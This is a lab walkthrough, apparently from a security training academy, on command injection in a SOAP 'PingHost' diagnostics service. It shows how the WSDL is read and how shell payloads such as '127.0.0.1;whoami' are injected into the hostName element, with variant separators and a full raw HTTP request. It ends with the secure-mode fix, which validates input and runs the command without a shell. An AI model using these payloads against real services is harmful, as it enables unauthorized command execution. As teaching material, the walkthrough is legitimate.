# Walkthrough — Legacy agent service: reading the WSDL to ping a host

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/AgentDiagnostics` ·
**Worker:** `legacy-agent-01` (Debian, `/bin/sh` = dash)

## 1. Get a key and read the WSDL

1. Sign in to NexaOps as `marcus.chen` and open **Developers**. Copy your API key; the SOAP services are listed
   there with their WSDL links.

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/AgentDiagnostics?wsdl"
   ```

2. Read the WSDL from the bottom up:
   - `<soap:address location=".../soap/AgentDiagnostics"/>` — where to POST;
   - the binding's `soapAction="urn:nexaops:agent:diagnostics:v1/PingHost"` — the `SOAPAction` header;
   - `targetNamespace="urn:nexaops:agent:diagnostics:v1"` — the namespace of the `PingHost` element;
   - the schema: `PingHost` has `hostName` (string) and `count` (int); the response has an `output` array.
   - the documentation: every call carries a WS-Security `UsernameToken` (user name + API key).

## 2. Call PingHost normally

3. Write the envelope to a file:

   ```bash
   cat > ping.xml <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                     xmlns:t="urn:nexaops:agent:diagnostics:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken>
           <wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password>
         </wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>
       <t:PingHost><hostName>app-01.nexaops.internal</hostName><count>1</count></t:PingHost>
     </soapenv:Body>
   </soapenv:Envelope>
   EOF
   curl -s -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:agent:diagnostics:v1/PingHost"' \
     --data-binary @ping.xml "$NX/soap/AgentDiagnostics"
   ```

   The `PingHostResponse` holds `<reachable>true</reachable>` and the raw `ping` output, one `<item>` per line —
   a program runs on the agent with your host name in its command line.

   Without the `Security` header, or with a wrong key, the answer is a `soap:Client` fault
   "Authentication failed…". An element in the wrong namespace gets a fault naming the right one.

## 3. Test for a shell

4. Replace the body with:

   ```xml
   <t:PingHost><hostName>127.0.0.1;echo nexaops-$((6*7))</hostName><count>1</count></t:PingHost>
   ```

   The last `<item>` is `nexaops-42`: arithmetic expansion only happens in a shell.

## 4. Execute the objective

5. ```xml
   <t:PingHost><hostName>127.0.0.1;whoami</hostName><count>1</count></t:PingHost>
   ```

   The last `<item>` of `<output>` is `svc-agent`. `|whoami`, `&amp;&amp; whoami` (an `&` must be written `&amp;`
   in XML) and a newline work too.

The same request as raw HTTP:

```http
POST /soap/AgentDiagnostics HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:diagnostics:v1/PingHost"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:diagnostics:v1"><soapenv:Header><wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username><wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken></wsse:Security></soapenv:Header><soapenv:Body><t:PingHost><hostName>127.0.0.1;whoami</hostName><count>1</count></t:PingHost></soapenv:Body></soapenv:Envelope>
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `legacy-agent-01` reports a `whoami` execution inside a `soap.ping` operation in vulnerable
mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `<hostName>app-01.nexaops.internal</hostName>` still works.
3. `<hostName>127.0.0.1;whoami</hostName>` now gets a `soap:Client` fault:
   `hostName must be a host name or IP address.`

## Why the fix works

```python
host = require_host(host)                                       # IP address or RFC 1123 host name
ctx.run(["ping", "-c", str(count), "-W", "2", "--", host])      # execve(): no shell
```

A SOAP envelope is structured, but the structure ends at the element: its text is whatever the client typed. The
service has to validate it before using it, and never hand it to a shell.
